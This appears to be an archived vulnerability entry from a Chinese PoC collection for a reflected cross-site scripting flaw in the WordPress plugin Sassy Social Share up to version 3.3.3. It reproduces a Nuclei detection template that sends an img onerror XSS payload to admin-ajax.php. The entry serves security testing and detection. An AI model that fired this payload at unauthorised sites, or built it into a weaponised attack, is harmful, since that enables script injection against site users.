---
title: 'sassy-social-share-xss: Sassy Social Share <=3.3.3 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: heateor
product: sassy social share
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/sassy-social-share.yaml
biupoc_url: https://poc.biu.life/ti/17-AjsBi6lIGqic0Lbsu0SJZh4bgDXLdMqrz9tc8REBf6CcysvviK9We4FjKKMlKa7zBupqPlEbJPYIAQQner53TUPLeq2JUGzuUKX40eYt1CzNCXKMN9w
references:
- https://wpscan.com/vulnerability/4631519b-2060-43a0-b69b-b3d7ed94c705/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-social-sharing-sassy-social-share-cross-site-scripting-3-3-3/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-social-sharing-sassy-social-share-cross-site-scripting-3-3-3
- https://wpscan.com/plugin/sassy-social-share/
- https://patchstack.com/database/wordpress/plugin/sassy-social-share/vulnerability/wordpress-sassy-social-share-plugin-3-3-58-authenticated-contributor-stored-cross-site-scripting-via-shortcode-vulnerability
- https://github.com/advisories/GHSA-x3mm-qc6h-xw5v
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/sassy-social-share/sassy-social-share-3356-authenticated-contributor-stored-cross-site-scripting
- https://www.pluginvulnerabilities.com/2019/11/06/vulnerability-details-reflected-cross-site-scripting-xss-in-sassy-social-share/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/sassy-social-share/social-sharing-plugin-sassy-social-share-3375-reflected-cross-site-scripting-via-heateor-mastodon-share-parameter
- https://github.com/ping-0day/templates/blob/main/sassy-social-share.yaml
---

# sassy-social-share-xss: Sassy Social Share <=3.3.3 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/17-AjsBi6lIGqic0Lbsu0SJZh4bgDXLdMqrz9tc8REBf6CcysvviK9We4FjKKMlKa7zBupqPlEbJPYIAQQner53TUPLeq2JUGzuUKX40eYt1CzNCXKMN9w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：sassy social share
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Sassy Social Share 3.3.3 and prior is vulnerable to cross-site scripting because certain AJAX endpoints return JSON data with no Content-Type header set and then use the default text/html. In other words, any JSON that has HTML will be rendered as such.

## PoC

```yaml
id: sassy-social-share-xss

info:
  name: Sassy Social Share <=3.3.3 - Cross-Site Scripting
  author: Random_Robbie
  severity: medium
  description: |
    WordPress Sassy Social Share 3.3.3 and prior is vulnerable to cross-site scripting because certain AJAX endpoints return JSON data with no Content-Type header set and then use the default text/html. In other words, any JSON that has HTML will be rendered as such.
  reference:
    - https://wpscan.com/vulnerability/4631519b-2060-43a0-b69b-b3d7ed94c705
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,wp,wpscan,wordpress,wp-plugin,sassy,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-admin/admin-ajax.php?action=heateor_sss_sharing_count&urls[%3Cimg%20src%3dx%20onerror%3dalert(document.domain)%3E]="

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '[{"<img src=x onerror=alert(document.domain)>":""}]'
          - 'facebook'
          - 'twitter'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'
        negative: true

      - type: status
        status:
          - 200
# digest: 490a00463044022073a754a13b27ce1895aac57a10747e69f52efa16007091b92595a9e31c3fecbe02204cf38c01514765d5083a358a421f736111b99ebec9b11b4e74de1bb48bcb5285:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sassy-social-share-xss-sassy-social-share-3-3-3-cross-site-scripting.yaml`](../../pocs/2025/2025_sassy-social-share-xss-sassy-social-share-3-3-3-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/sassy-social-share.yaml
- https://wpscan.com/vulnerability/4631519b-2060-43a0-b69b-b3d7ed94c705/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-social-sharing-sassy-social-share-cross-site-scripting-3-3-3/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-social-sharing-sassy-social-share-cross-site-scripting-3-3-3
- https://wpscan.com/plugin/sassy-social-share/
- https://patchstack.com/database/wordpress/plugin/sassy-social-share/vulnerability/wordpress-sassy-social-share-plugin-3-3-58-authenticated-contributor-stored-cross-site-scripting-via-shortcode-vulnerability
- https://github.com/advisories/GHSA-x3mm-qc6h-xw5v
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/sassy-social-share/sassy-social-share-3356-authenticated-contributor-stored-cross-site-scripting
- https://www.pluginvulnerabilities.com/2019/11/06/vulnerability-details-reflected-cross-site-scripting-xss-in-sassy-social-share/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/sassy-social-share/social-sharing-plugin-sassy-social-share-3375-reflected-cross-site-scripting-via-heateor-mastodon-share-parameter
- https://github.com/ping-0day/templates/blob/main/sassy-social-share.yaml
